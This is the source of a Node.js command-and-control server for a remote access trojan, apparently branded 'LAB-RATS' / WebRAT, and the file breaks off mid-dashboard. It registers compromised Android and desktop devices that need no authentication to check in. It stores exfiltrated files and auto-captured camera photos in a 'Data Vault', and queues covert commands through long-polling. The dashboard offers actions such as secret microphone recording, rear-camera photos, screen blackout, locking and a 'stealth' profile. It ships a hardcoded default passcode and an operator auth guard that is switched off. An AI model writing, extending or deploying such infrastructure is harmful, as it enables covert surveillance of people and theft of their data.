// Render Deploy Trigger v1.6.0-blob-engine
require('dotenv').config();
const express = require('express');
const cors = require('cors');
const helmet = require('helmet');
const cookieParser = require('cookie-parser');
const path = require('path');
const fs = require('fs');
const jwt = require('jsonwebtoken');

const authRoutes = require('./routes/auth');
const { requireAuth, ACCESS_SECRET } = require('./middleware/auth');

const app = express();
const PORT = process.env.PORT || 10000;
const C2_PASSWORD = process.env.C2_PASSWORD || 'admin1337';
let currentC2Password = C2_PASSWORD;

// 1. REQUIRED ON RENDER: Trust Render's reverse proxy for rate limiting & secure cookies
app.set('trust proxy', 1);

// Prevent browser caching on mobile and desktop browsers
app.use((req, res, next) => {
  res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, max-age=0');
  res.setHeader('Pragma', 'no-cache');
  res.setHeader('Expires', '0');
  next();
});

app.use(helmet({ contentSecurityPolicy: false }));

// 2. CORS Setup (Allows browser to send and receive HttpOnly cookies)
app.use(cors({
  origin: process.env.FRONTEND_URL || true,
  credentials: true
}));

app.use(cookieParser());
app.use(express.json({ limit: '50mb' }));
app.use(express.urlencoded({ extended: true, limit: '50mb' }));

app.use('/api/auth', authRoutes);

// Example of a protected route on Render
app.get('/api/profile', requireAuth, (req, res) => {
  res.json({ message: 'Authenticated on Render', userId: req.user.userId });
});

app.post('/login', (req, res, next) => {
    req.url = '/login';
    authRoutes(req, res, next);
});
app.post('/rotate', (req, res, next) => {
    req.url = '/rotate';
    authRoutes(req, res, next);
});
app.post('/logout', (req, res, next) => {
    req.url = '/logout';
    authRoutes(req, res, next);
});
app.get('/logout', (req, res) => {
    res.send(`<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>LAB-RATS | SESSION TERMINATED</title>
    <link href="https://fonts.googleapis.com/css2?family=Orbitron:wght@700;900&display=swap" rel="stylesheet">
    <style>
        body { background: #02080d; color: #ff3131; font-family: 'Orbitron', sans-serif; display: flex; align-items: center; justify-content: center; height: 100vh; margin: 0; text-align: center; }
        .card { background: rgba(15,15,25,0.85); border: 1px solid #ff3131; padding: 40px 30px; border-radius: 16px; box-shadow: 0 0 40px rgba(255,49,49,0.25); max-width: 450px; width: 90%; }
        h1 { font-size: 1.5rem; letter-spacing: 2px; margin-bottom: 15px; }
        p { color: #00f2ff; font-size: 0.85rem; letter-spacing: 1px; opacity: 0.8; }
    </style>
</head>
<body>
    <div class="card">
        <h1>SESSION TERMINATED</h1>
        <p>UPLINK DISCONNECTED // SESSION CLOSED</p>
    </div>
</body>
</html>`);
});

app.get(['/c2/render_c2_header*', '/c2/header_render*'], (req, res) => {
    res.setHeader('Content-Type', 'image/png');
    res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, max-age=0');
    res.setHeader('Pragma', 'no-cache');
    res.setHeader('Expires', '0');
    const renderPath = path.join(__dirname, 'c2', 'render_c2_header.png');
    if (fs.existsSync(renderPath)) {
        res.sendFile(renderPath);
    } else {
        res.sendFile(path.join(__dirname, 'c2', 'header_dashboard.png'));
    }
});

app.get('/c2/header_dashboard*', (req, res) => {
    res.setHeader('Content-Type', 'image/png');
    res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, max-age=0');
    res.setHeader('Pragma', 'no-cache');
    res.setHeader('Expires', '0');
    res.sendFile(path.join(__dirname, 'c2', 'header_dashboard.png'));
});

app.get(['/c2/header_mac*', '/c2/apple_header*'], (req, res) => {
    res.setHeader('Content-Type', 'image/png');
    res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, max-age=0');
    res.setHeader('Pragma', 'no-cache');
    res.setHeader('Expires', '0');
    const macPath = path.join(__dirname, 'c2', 'header_mac.png');
    if (fs.existsSync(macPath)) {
        res.sendFile(macPath);
    } else {
        res.sendFile(path.join(__dirname, 'c2', 'header_dashboard.png'));
    }
});

app.get(['/c2/header_windows*', '/c2/windows_header*'], (req, res) => {
    res.setHeader('Content-Type', 'image/png');
    res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, max-age=0');
    res.setHeader('Pragma', 'no-cache');
    res.setHeader('Expires', '0');
    const winPath = path.join(__dirname, 'c2', 'header_windows.png');
    if (fs.existsSync(winPath)) {
        res.sendFile(winPath);
    } else {
        res.sendFile(path.join(__dirname, 'c2', 'header_dashboard.png'));
    }
});

app.get(['/c2/header_linux*', '/c2/linux_header*'], (req, res) => {
    res.setHeader('Content-Type', 'image/png');
    res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, max-age=0');
    res.setHeader('Pragma', 'no-cache');
    res.setHeader('Expires', '0');
    const linPath = path.join(__dirname, 'c2', 'header_linux.png');
    if (fs.existsSync(linPath)) {
        res.sendFile(linPath);
    } else {
        res.sendFile(path.join(__dirname, 'c2', 'header_dashboard.png'));
    }
});

app.use('/c2', express.static(path.join(__dirname, 'c2'), {
    setHeaders: (res) => {
        res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, max-age=0');
        res.setHeader('Pragma', 'no-cache');
        res.setHeader('Expires', '0');
    }
}));

app.use('/c2/panel', express.static(path.join(__dirname, 'c2', 'panel'), {
    setHeaders: (res) => {
        res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, max-age=0');
    }
}));
app.get('/panel', (req, res) => res.redirect('/c2/panel/'));

const UPLOADS_DIR = path.join(__dirname, 'uploads');
if (!fs.existsSync(UPLOADS_DIR)) {
    fs.mkdirSync(UPLOADS_DIR, { recursive: true });
}
app.use('/c2/downloads', express.static(UPLOADS_DIR));

const devices = new Map();
const commandQueues = new Map();
const pendingResponses = new Map();
const longPollWaiters = new Map(); // deviceId -> Array of res objects
const exfiltratedFiles = [];

const DATA_FILE = path.join(__dirname, 'devices.json');

function loadData() {
    try {
        if (fs.existsSync(DATA_FILE)) {
            const raw = fs.readFileSync(DATA_FILE, 'utf8');
            const json = JSON.parse(raw);
            if (json.devices && Array.isArray(json.devices)) {
                json.devices.forEach(d => {
                    if (d && (d.deviceId || d.model || d.brand)) {
                        const id = d.deviceId || d.brand || d.model;
                        if (id === 'samsung' || d.model === 'SM-F731W' || (d.brand === 'samsung' && d.ip === '127.0.0.1')) {
                            return;
                        }
                        devices.set(id, d);
                    }
                });
            }
            if (json.uploads && Array.isArray(json.uploads)) {
                exfiltratedFiles.push(...json.uploads);
            }
        }
    } catch (e) {}
}

function saveData() {
    try {
        const data = {
            devices: Array.from(devices.values()),
            uploads: exfiltratedFiles.slice(0, 200)
        };
        fs.writeFileSync(DATA_FILE, JSON.stringify(data, null, 2), 'utf8');
    } catch (e) {}
}

loadData();

function syncUploadsDirectory() {
    try {
        if (!fs.existsSync(UPLOADS_DIR)) return;
        const filesOnDisk = fs.readdirSync(UPLOADS_DIR);
        filesOnDisk.forEach(filename => {
            if (filename.startsWith('.')) return;
            const exists = exfiltratedFiles.some(f => f.filename === filename);
            if (!exists) {
                const filePath = path.join(UPLOADS_DIR, filename);
                const stats = fs.statSync(filePath);

                let origName = filename;
                const match = filename.match(/^\d+_(.+)$/);
                if (match) origName = match[1];

                exfiltratedFiles.unshift({
                    id: Math.random().toString(36).substring(7),
                    filename: filename,
                    originalName: origName,
                    deviceId: 'Exfiltrated_Payload',
                    size: stats.size,
                    timestamp: stats.mtime.toISOString()
                });
            }
        });
    } catch (e) {}
}

syncUploadsDirectory();

function getLocalTimezoneDisplay() {
    try {
        return Intl.DateTimeFormat().resolvedOptions().timeZone || 'SYSTEM_LOCAL';
    } catch (e) {
        return 'SYSTEM_LOCAL';
    }
}

function formatTime(isoString) {
    if (!isoString) return 'N/A';
    try {
        const d = new Date(isoString);
        if (isNaN(d.getTime())) return String(isoString);
        const datePart = d.toLocaleDateString('en-US', { month: '2-digit', day: '2-digit', year: 'numeric' });
        const timePart = d.toLocaleTimeString('en-US', { hour: '2-digit', minute: '2-digit', second: '2-digit', hour12: true });
        return `${datePart} &nbsp; ${timePart}`;
    } catch (e) {
        return String(isoString);
    }
}

function formatFileSize(bytes) {
    if (!bytes || bytes === 0) return '0 B';
    const k = 1024;
    const sizes = ['B', 'KB', 'MB', 'GB'];
    const i = Math.floor(Math.log(bytes) / Math.log(k));
    return parseFloat((bytes / Math.pow(k, i)).toFixed(1)) + ' ' + sizes[i];
}

let lastActiveDeviceId = null;

function getCookie(cookieHeader, name) {
    if (!cookieHeader) return null;
    const matches = cookieHeader.match(new RegExp('(?:^|; )' + name.replace(/([\.$?*|{}\(\)\[\]\\\/\+^])/g, '\\$1') + '=([^;]*)'));
    return matches ? decodeURIComponent(matches[1]) : null;
}

function isAuthenticated(req) {
    const accessToken = req.cookies?.access_token || getCookie(req.headers?.cookie, 'access_token');
    if (accessToken) {
        try {
            jwt.verify(accessToken, process.env.ACCESS_SECRET || ACCESS_SECRET);
            return true;
        } catch (e) {}
    }
    const token = getCookie(req.headers?.cookie, 'c2_auth_token');
    return token === 'AUTH_OK_1337';
}

function dispatchCommand(deviceId, cmd) {
    let waiters = longPollWaiters.get(deviceId) || [];
    while (waiters.length > 0) {
        let res = waiters.shift();
        if (res && !res.headersSent && !res.writableEnded && res.socket && !res.socket.destroyed) {
            try {
                res.json(cmd);
                return true;
            } catch (e) {
                // Socket was closed - continue checking next poll waiter
            }
        }
    }
    if (!commandQueues.has(deviceId)) commandQueues.set(deviceId, []);
    commandQueues.get(deviceId).push(cmd);
    return false;
}

// LOGIN HTML PAGE
function serveLoginPage(req, res, errorMsg = '') {
    const html = `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=0">
    <title>LAB-RATS | C2 LOGIN</title>
    <link href="https://fonts.googleapis.com/css2?family=Aldrich&family=JetBrains+Mono:wght@400;700&family=Orbitron:wght@400;700;900&display=swap" rel="stylesheet">
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; }
        body { background-color: #02080d; background-image: radial-gradient(circle at 50% 0%, rgba(0,242,255,.16) 0, rgba(0,168,179,.05) 40%, transparent 80%), radial-gradient(circle at 0% 100%, rgba(0,242,255,.09) 0, transparent 50%), radial-gradient(circle at 100% 100%, rgba(0,242,255,.09) 0, transparent 50%); color: #00f2ff; font-family: 'Orbitron', sans-serif; display: flex; flex-direction: column; align-items: center; justify-content: center; min-height: 100vh; width: 100%; overflow-x: hidden; padding: 15px; }
        .login-card { background: rgba(15,15,25,0.75); backdrop-filter: blur(8px); -webkit-backdrop-filter: blur(8px); border: 1px solid #00f2ff; padding: 35px 25px; border-radius: 16px; text-align: center; box-shadow: 0 0 50px rgba(0,242,255,0.2); width: 100%; max-width: 450px; position: relative; overflow: hidden; word-break: break-word; overflow-wrap: break-word; }
        .title-font { font-family: 'Orbitron', sans-serif !important; font-weight: 900 !important; font-size: clamp(1.1rem, 5vw, 1.6rem) !important; letter-spacing: 2px !important; margin-bottom: 20px; color: #00f2ff; line-height: 1.2; text-transform: uppercase; word-break: break-word; overflow-wrap: break-word; }
        input[type=password] { background: #000; border: 1px solid rgba(0,242,255,0.4); color: #fff; padding: 14px; margin-bottom: 20px; width: 100%; border-radius: 8px; outline: none; text-align: center; font-family: 'Orbitron', monospace; font-size: 16px; transition: 0.3s; }
        input[type=password]:focus { border-color: #00f2ff; box-shadow: 0 0 20px rgba(0,242,255,0.3); }
        button { background: rgba(0,242,255,0.1); border: 1px solid #00f2ff; color: #00f2ff; padding: 14px 28px; width: 100%; border-radius: 8px; font-weight: 900; font-family: 'Orbitron', sans-serif; cursor: pointer; letter-spacing: 2px; text-transform: uppercase; transition: 0.3s; }
        button:hover { background: #00f2ff; color: #000; box-shadow: 0 0 30px #00f2ff; }
        .error-msg { color: #ff3131; font-size: 0.75rem; margin-bottom: 15px; font-weight: bold; letter-spacing: 1px; word-break: break-word; }
        @media (max-width: 480px) {
            .login-card { padding: 22px 16px !important; max-width: 95vw !important; }
            .title-font { font-size: 1.15rem !important; letter-spacing: 1px !important; margin-bottom: 14px !important; }
            input[type=password], button { padding: 12px !important; font-size: 14px !important; }
        }
    </style>
</head>
<body>
    <div class="login-card">
        <img src="/c2/render_c2_header.png?v=${Date.now()}" style="width: 100%; max-width: 360px; height: auto; margin: 0 auto 20px auto; display: block; object-fit: contain;" alt="LAB-RATS">
        <div class="title-font">C2 OPERATOR AUTH</div>
        ${errorMsg ? `<div class="error-msg">${errorMsg}</div>` : ''}
        <form action="/login" method="POST">
            <input type="password" name="password" placeholder="ENTER C2 PASSCODE" required autofocus>
            <button type="submit">AUTHENTICATE</button>
        </form>
    </div>
    <div class="card" style="text-align: center; color: var(--neon-cyan); font-size: 0.65rem; margin-top: 20px; font-family: 'Orbitron', sans-serif; letter-spacing: 0.5px; line-height: 1.5; padding: 10px; max-width: 450px; width: 100%; word-break: break-word; overflow-wrap: break-word;">
        &copy;K4N3CO.LABS 2026 // "The ones who MIND don't matter... The ones who MATTER don't mind..." // Push the Limits
    </div>
</body>
</html>`;
    res.send(html);
}

// LOGIN GET ROUTE
app.get('/login', (req, res) => {
    return serveLoginPage(req, res);
});

// Ingestion Handler for device check-ins
function handleCheckin(req, res) {
    try {
        const contentType = req.headers['content-type'] || '';
        if (contentType.includes('multipart/form-data')) {
            return handleFileUpload(req, res);
        }

        const payload = req.body || {};
        const query = req.query || {};
        const data = { ...query, ...payload };

        const brand = data.brand || data.manufacturer || 'Android';
        const model = data.model || data.device || 'Device';
        const deviceId = data.deviceId || data.model || data.device || brand || 'Android Target';

        const existing = devices.get(deviceId);
        let alias = (existing && existing.alias && existing.alias.trim()) ? existing.alias.trim() : '';
        if (data.alias && data.alias.trim() && data.alias.trim() !== deviceId) {
            alias = data.alias.trim();
        }

        const entry = {
            ...data,
            deviceId,
            brand,
            model,
            alias,
            os: data.os || (existing ? existing.os : 'Android 16'),
            battery: data.battery || (existing ? existing.battery : '100%'),
            ip: data.ip || req.ip || (existing ? existing.ip : '127.0.0.1'),
            port: data.port || (existing ? existing.port : 9191),
            stealth: (data.stealth !== undefined && data.stealth !== null) ? (data.stealth === true || data.stealth === 'true' || data.stealth === 1 || data.stealth === '1') : (existing && existing.stealth !== undefined ? existing.stealth : true),
            lastSeen: new Date().toISOString()
        };

        devices.set(deviceId, entry);
        saveData();

        console.log(`[CHECKIN SUCCESS] DeviceId: ${deviceId} | Alias: "${alias}" | Brand: ${brand} | Model: ${model} | IP: ${entry.ip}`);
        res.json({ success: true, message: 'Check-in recorded' });
    } catch (err) {
        res.status(400).json({ success: false, error: err.message });
    }
}

// File Upload / Exfiltration Handler
function handleFileUpload(req, res) {
    try {
        const contentType = req.headers['content-type'] || '';
        const deviceId = req.headers['x-device-id'] || req.query.deviceId || 'Unknown_Target';

        if (!contentType.includes('multipart/form-data')) {
            return res.status(400).json({ success: false, error: 'Expected multipart/form-data' });
        }

        const boundary = contentType.split('boundary=')[1];
        if (!boundary) {
            return res.status(400).json({ success: false, error: 'No boundary found' });
        }

        let bodyBuffer = [];
        req.on('data', chunk => bodyBuffer.push(chunk));
        req.on('end', () => {
            try {
                const buffer = Buffer.concat(bodyBuffer);
                const boundaryStr = '--' + boundary;
                const parts = buffer.toString('binary').split(boundaryStr);

                let savedFile = null;

                for (let part of parts) {
                    if (part.includes('filename="')) {
                        const filenameMatch = part.match(/filename="([^"]+)"/);
                        const filename = filenameMatch ? filenameMatch[1] : `exfil_${Date.now()}.dat`;

                        const headerEnd = part.indexOf('\r\n\r\n');
                        if (headerEnd !== -1) {
                            let fileDataBinary = part.substring(headerEnd + 4);
                            if (fileDataBinary.endsWith('\r\n')) {
                                fileDataBinary = fileDataBinary.substring(0, fileDataBinary.length - 2);
                            }

                            const safeFilename = `${Date.now()}_${filename.replace(/[^a-zA-Z0-9_\.-]/g, '_')}`;
                            const filePath = path.join(UPLOADS_DIR, safeFilename);

                            fs.writeFileSync(filePath, Buffer.from(fileDataBinary, 'binary'));

                            const duration = req.headers['x-duration'] || req.query.duration || null;
                            const fileEntry = {
                                id: Math.random().toString(36).substring(7),
                                filename: safeFilename,
                                originalName: filename,
                                deviceId,
                                size: Buffer.byteLength(fileDataBinary, 'binary'),
                                duration: duration,
                                timestamp: new Date().toISOString()
                            };

                            exfiltratedFiles.unshift(fileEntry);
                            saveData();
                            savedFile = fileEntry;

                            console.log(`[EXFIL SUCCESS] Saved ${filename} (${fileEntry.size} bytes) from device ${deviceId}`);
                        }
                    }
                }

                if (savedFile) {
                    res.json({ success: true, message: 'File ingested into Data Vault', file: savedFile });
                } else {
                    res.status(400).json({ success: false, error: 'No file found in multipart payload' });
                }
            } catch (err) {
                console.error('[EXFIL ERROR]', err.message);
                res.status(500).json({ success: false, error: err.message });
            }
        });
    } catch (err) {
        res.status(500).json({ success: false, error: err.message });
    }
}

// Unauthenticated Device Check-in & Exfiltration Routes
app.all('/checkin', handleCheckin);
app.all('/checkin/', handleCheckin);
app.all('/api/checkin', handleCheckin);
app.all('/api/checkin/', handleCheckin);
app.post('/checkin', handleCheckin);

app.all('/upload', handleFileUpload);
app.all('/upload/', handleFileUpload);
app.all('/api/upload', handleFileUpload);
app.all('/api/upload/', handleFileUpload);
app.post('/upload', handleFileUpload);

// Device command polling with Instant Long-Polling
function handleTunnelPoll(req, res) {
    const id = req.query.deviceId;
    if (!id) return res.json({});

    if (devices.has(id)) {
        const dev = devices.get(id);
        dev.lastSeen = new Date().toISOString();
    }

    const queue = commandQueues.get(id) || [];
    if (queue.length > 0) {
        return res.json(queue.shift());
    }

    let polls = longPollWaiters.get(id) || [];
    polls = polls.filter(r => r && !r.headersSent && !r.writableEnded && r.socket && !r.socket.destroyed);
    polls.push(res);
    longPollWaiters.set(id, polls);

    req.on('close', () => {
        let list = longPollWaiters.get(id) || [];
        longPollWaiters.set(id, list.filter(r => r !== res));
    });

    setTimeout(() => {
        let list = longPollWaiters.get(id) || [];
        if (list.includes(res)) {
            longPollWaiters.set(id, list.filter(r => r !== res));
            if (!res.headersSent) res.json({});
        }
    }, 10000);
}
app.get('/tunnel-poll', handleTunnelPoll);
app.get('/checkin/tunnel-poll', handleTunnelPoll);

// Device command response
function handleTunnelResponse(req, res) {
    let data = req.body || {};
    if (typeof data === 'string') {
        try { data = JSON.parse(data); } catch (e) {}
    }
    const requestId = data.id || data.requestId;
    const pending = pendingResponses.get(requestId);
    if (pending) {
        pendingResponses.delete(requestId);
        const buf = Buffer.from(data.payload || '', 'base64');

        // Automatically ingest camera photo payloads into Exfiltrated Data Vault
        if (pending.path && pending.path.includes('/camera/photo') && buf.length > 1000) {
            try {
                const targetDeviceId = pending.deviceId || data.deviceId || 'Target';
                const filename = `photo_quick_${Date.now()}.jpg`;
                const filePath = path.join(UPLOADS_DIR, filename);
                fs.writeFileSync(filePath, buf);

                const fileEntry = {
                    id: Math.random().toString(36).substring(7),
                    filename: filename,
                    originalName: filename,
                    deviceId: targetDeviceId,
                    size: buf.length,
                    duration: null,
                    timestamp: new Date().toISOString()
                };

                exfiltratedFiles.unshift(fileEntry);
                saveData();
                console.log(`[VAULT AUTO-INGEST] Captured photo (${buf.length} bytes) saved to vault for ${targetDeviceId}`);
            } catch (err) {
                console.error('[VAULT AUTO-INGEST ERROR]', err.message);
            }
        }

        pending.res.status(data.status || 200);
        if (data.contentType) pending.res.setHeader('Content-Type', data.contentType);
        if (data.setCookie) pending.res.setHeader('Set-Cookie', data.setCookie);
        if (data.headers) {
            for (const [hk, hv] of Object.entries(data.headers)) {
                if (hk.toLowerCase() === 'set-cookie') {
                    pending.res.setHeader('Set-Cookie', hv);
                } else if (hk.toLowerCase() !== 'content-type') {
                    pending.res.setHeader(hk, hv);
                }
            }
        }

        let sendBuf = buf;
        const targetDev = pending.deviceId ? devices.get(pending.deviceId) : null;
        if (targetDev && targetDev.alias && targetDev.alias.trim() && pending.path && (pending.path.includes('/terminal') || pending.path.includes('/ghost') || pending.path.includes('/camera') || pending.path.includes('/files') || pending.path.includes('/device'))) {
            try {
                let htmlStr = buf.toString('utf8');
                const customAlias = targetDev.alias.trim();
                if (htmlStr.includes(pending.deviceId)) {
                    htmlStr = htmlStr.split(pending.deviceId).join(customAlias);
                    sendBuf = Buffer.from(htmlStr, 'utf8');
                }
            } catch (e) {}
        }

        pending.res.send(sendBuf);
    }
    res.json({ success: true });
}
app.post('/tunnel-response', handleTunnelResponse);
app.post('/checkin/tunnel-response', handleTunnelResponse);

// Endpoint for Target System Monitor Metrics (Single Target Dashboard Isolation)
app.get(['/terminal/targets', '/proxy/terminal/targets'], (req, res) => {
    let deviceId = req.query.deviceId || getCookie(req.headers?.cookie, 'c2_target_device') || lastActiveDeviceId;
    let dev = deviceId ? devices.get(deviceId) : null;
    if (!dev && devices.size > 0) {
        dev = Array.from(devices.values())[0];
    }

    if (dev) {
        const ageSec = (Date.now() - new Date(dev.lastSeen || 0).getTime()) / 1000;
        const status = ageSec < 45 ? 'ONLINE' : 'OFFLINE';
        const profile = dev.stealth ? 'STEALTH' : 'NORMAL';
        const displayName = (dev.alias && dev.alias.trim()) ? dev.alias.trim() : (dev.brand || dev.deviceId);

        return res.json({
            success: true,
            targets: [{
                deviceId: displayName,
                model: dev.model || 'SM-F731W',
                osVersion: 'Android ' + (dev.os || '16'),
                battery: dev.battery || '100%',
                endpointIp: (dev.ip || '127.0.0.1') + ':' + (dev.port || 9191),
                status: status,
                profile: profile,
                lastCheckIn: dev.lastSeen || new Date().toISOString()
            }]
        });
    }

    return res.json({
        success: true,
        targets: [{
            deviceId: deviceId || 'Target_Device',
            model: 'SM-F731W',
            osVersion: 'Android 16',
            battery: '100%',
            endpointIp: '127.0.0.1:9191',
            status: 'ONLINE',
            profile: 'NORMAL',
            lastCheckIn: new Date().toISOString()
        }]
    });
});

// AUTHENTICATION GUARD MIDDLEWARE FOR OPERATOR ROUTES
// Bypassed: Authentication is handled exclusively on-device via PasswordHasher / FirebaseConfig
app.use((req, res, next) => {
    return next();
});

// Delete Exfiltrated File Endpoint
app.post('/api/delete-exfil', (req, res) => {
    try {
        const { id } = req.body || {};
        const idx = exfiltratedFiles.findIndex(f => f.id === id);
        if (idx !== -1) {
            const item = exfiltratedFiles[idx];
            const filePath = path.join(UPLOADS_DIR, item.filename);
            try { if (fs.existsSync(filePath)) fs.unlinkSync(filePath); } catch (e) {}
            exfiltratedFiles.splice(idx, 1);
            saveData();
            console.log(`[EXFIL DELETED] Removed file ${item.filename}`);
            return res.json({ success: true });
        }
        res.status(404).json({ success: false, error: 'File not found' });
    } catch (e) {
        res.status(500).json({ success: false, error: e.message });
    }
});

// Device Rename / Alias API Endpoint
app.post('/api/rename-device', (req, res) => {
    try {
        const { deviceId, alias } = req.body || {};
        if (deviceId && devices.has(deviceId)) {
            const dev = devices.get(deviceId);
            dev.alias = (alias || '').trim();
            devices.set(deviceId, dev);
            saveData();
            console.log(`[ALIAS UPDATED] Device ${deviceId} renamed to "${dev.alias}"`);
            return res.json({ success: true, alias: dev.alias });
        }
        res.status(400).json({ success: false, error: 'Device not found' });
    } catch (e) {
        res.status(500).json({ success: false, error: e.message });
    }
});

// Route Handler for Render C2 Dashboard Navigation
app.get(['/c2-dashboard', '/c2-home', '/render-c2'], (req, res) => {
    return res.redirect('/');
});

// WebRAT panel pages are loaded by JS via index.php?target=<section>
app.get('/index.php', (req, res) => {
    const allowed = ['panel', 'builder', 'community', 'notify', 'settings', 'subs'];
    const target = String(req.query.target || 'panel').toLowerCase();
    const dir = allowed.includes(target) ? target : 'panel';
    res.sendFile(path.join(__dirname, 'c2', 'panel', dir, 'index.html'));
});

// Full WebRAT panel copy: serve its assets at the site root (index served by GET / below)
app.use(express.static(path.join(__dirname, 'c2', 'panel'), {
    index: false,
    setHeaders: (res) => {
        res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, max-age=0');
    }
}));

// GET / serves the WebRAT panel, or handles agent GET check-ins
app.get('/', (req, res) => {
    if (req.query && (req.query.ip || req.query.device || req.query.model || req.query.deviceId)) {
        return handleCheckin(req, res);
    }
    res.sendFile(path.join(__dirname, 'c2', 'panel', 'index.html'));
});

// GET /dashboard serves the Operator Dashboard HTML
app.get('/dashboard', (req, res) => {
    if (req.query && (req.query.ip || req.query.device || req.query.model || req.query.deviceId)) {
        return handleCheckin(req, res);
    }

    syncUploadsDirectory();

    const deviceList = Array.from(devices.values()).filter(d => d.deviceId !== 'samsung' && d.model !== 'SM-F731W' && !(d.brand === 'samsung' && d.ip === '127.0.0.1'));
    const onlineCount = deviceList.filter(d => (Date.now() - new Date(d.lastSeen || 0).getTime()) / 1000 < 45).length;

    let devicesHtml = deviceList.length === 0 ?
        '<tr><td colspan="9" style="text-align: center; color: #888; padding: 20px;">NO ACTIVE TARGETS CONNECTED</td></tr>' :
        deviceList.map(d => {
            const displayName = (d.alias && d.alias.trim()) ? d.alias.trim() : (d.brand || d.deviceId || 'samsung');
            const subName = (d.alias && d.alias.trim()) ? ` (${d.brand || ''})` : '';

            const ageSec = (Date.now() - new Date(d.lastSeen || 0).getTime()) / 1000;
            let statusBadge = '';
            if (ageSec < 45) {
                statusBadge = '<span style="color:var(--neon-green); font-weight:bold; display:inline-flex; align-items:center; gap:5px;"><span style="display:inline-block; width:7px; height:7px; border-radius:50%; background:var(--neon-green); box-shadow:0 0 6px var(--neon-green);"></span>ONLINE</span>';
            } else if (ageSec < 300) {
                statusBadge = '<span style="color:var(--neon-yellow); font-weight:bold; display:inline-flex; align-items:center; gap:5px;"><span style="display:inline-block; width:7px; height:7px; border-radius:50%; background:var(--neon-yellow); box-shadow:0 0 6px var(--neon-yellow);"></span>IDLE</span>';
            } else {
                statusBadge = '<span style="color:var(--danger); font-weight:bold; display:inline-flex; align-items:center; gap:5px;"><span style="display:inline-block; width:7px; height:7px; border-radius:50%; background:var(--danger); box-shadow:0 0 6px var(--danger);"></span>OFFLINE</span>';
            }

            const isAnyActive = d.blackout || d.locked || d.flashlight || d.recording;
            const dropdownGreenLight = isAnyActive ?
                '<span style="display:inline-block; width:10px; height:10px; border-radius:50%; background:var(--neon-green); box-shadow:0 0 10px var(--neon-green), 0 0 20px var(--neon-green);" title="Action Active / Running"></span>' :
                '';

            const rawIp = d.ip || 'N/A';
            const port = d.port || '9191';
            const formattedEndpoint = rawIp.includes(':')
                ? `<span style="white-space: nowrap !important; font-family: monospace;">[${rawIp}]:${port}</span>`
                : `<span style="white-space: nowrap !important; font-family: monospace;">${rawIp}:${port}</span>`;

            const isDesktopTarget = (d.brand && (d.brand.toLowerCase().includes('win') || d.brand.toLowerCase().includes('darwin') || d.brand.toLowerCase().includes('mac') || d.brand.toLowerCase().includes('linux'))) ||
                                   (d.deviceId && (d.deviceId.toLowerCase().startsWith('win') || d.deviceId.toLowerCase().startsWith('dar') || d.deviceId.toLowerCase().startsWith('lin')));

            const actionsDropdownHtml = isDesktopTarget ? '' : `
                        <select onchange="dispatchQuickCommand('${d.deviceId}', this.value); this.selectedIndex=0;" style="background: rgba(0,242,255,0.08) !important; color: var(--neon-cyan) !important; border: 1px solid var(--neon-cyan) !important; font-size: 0.65rem !important; padding: 4px 6px !important; border-radius: 6px !important; cursor: pointer; outline: none; width: auto !important; height: auto !important;">
                            <option value="" disabled selected>⚡ ACTIONS</option>
                            <option value="mic">🎙️ Record Mic (60s)</option>
                            <option value="flashlight">🔦 Toggle Flashlight</option>
                            <option value="blackout">🕶️ Toggle Blackout</option>
                            <option value="lock">🔒 Toggle Lock</option>
                            <option value="volume">🔊 Max Vol + Vibrate</option>
                            <option value="photo">📷 Quick Photo (Rear)</option>
                        </select>
                        ${dropdownGreenLight}`;

            return `
            <tr>
                <td style="font-family: monospace; color: var(--neon-cyan); white-space: nowrap !important; vertical-align: middle;">
                    <div style="display: inline-flex; align-items: center; gap: 5px; vertical-align: middle;">
                        <span onclick="renameDevice('${d.deviceId}', '${(d.alias || '').replace(/'/g, "\\'")}')" style="cursor:pointer; font-size:0.6rem; opacity:0.75; transition:opacity 0.2s; line-height:1; user-select:none;" onmouseover="this.style.opacity=1" onmouseout="this.style.opacity=0.75" title="Rename Target">✏️</span>
                        <span>${displayName}</span><span style="color:#666; font-size:0.68rem;">${subName}</span>
                    </div>
                </td>
                <td style="vertical-align: middle; white-space: nowrap !important;">${d.model || 'SM-F731W'}</td>
                <td style="vertical-align: middle; white-space: nowrap !important;">${isDesktopTarget ? (d.os || 'Desktop') : 'Android ' + (d.os || '16')}</td>
                <td style="vertical-align: middle; white-space: nowrap !important;">${d.battery || '100%'}</td>
                <td style="font-family: monospace; color: var(--neon-green); vertical-align: middle; white-space: nowrap !important;">${formattedEndpoint}</td>
                <td style="vertical-align: middle;">${statusBadge}</td>
                <td style="vertical-align: middle;">${d.stealth ? '<span style="color:var(--neon-orange)">STEALTH</span>' : '<span style="color:var(--neon-green)">NORMAL</span>'}</td>
                <td class="c2-last-seen" data-ts="${d.lastSeen || ''}" style="font-size: 0.72rem; color: #aaa; vertical-align: middle;">${formatTime(d.lastSeen)}</td>
                <td style="vertical-align: middle; white-space: nowrap;">
                    <div style="display: inline-flex; align-items: center; gap: 8px;">
                        <a href="/proxy/?deviceId=${encodeURIComponent(d.deviceId)}" style="background: var(--neon-cyan); color: #000; padding: 5px 10px; border-radius: 6px; text-decoration: none; font-weight: bold; font-size: 0.65rem; display: inline-block;">CONNECT</a>
                        ${actionsDropdownHtml}
                    </div>
                </td>
            </tr>
            `;
        }).join('');

    let exfilHtml = exfiltratedFiles.length === 0 ?
        '<tr><td colspan="5" style="text-align: center; color: #888; padding: 20px;">NO EXFILTRATED DATA RECEIVED YET</td></tr>' :
        exfiltratedFiles.map(f => {
            const devObj = devices.get(f.deviceId);
            const devLabel = devObj ? ((devObj.alias && devObj.alias.trim()) ? devObj.alias.trim() : (devObj.brand || f.deviceId)) : f.deviceId;
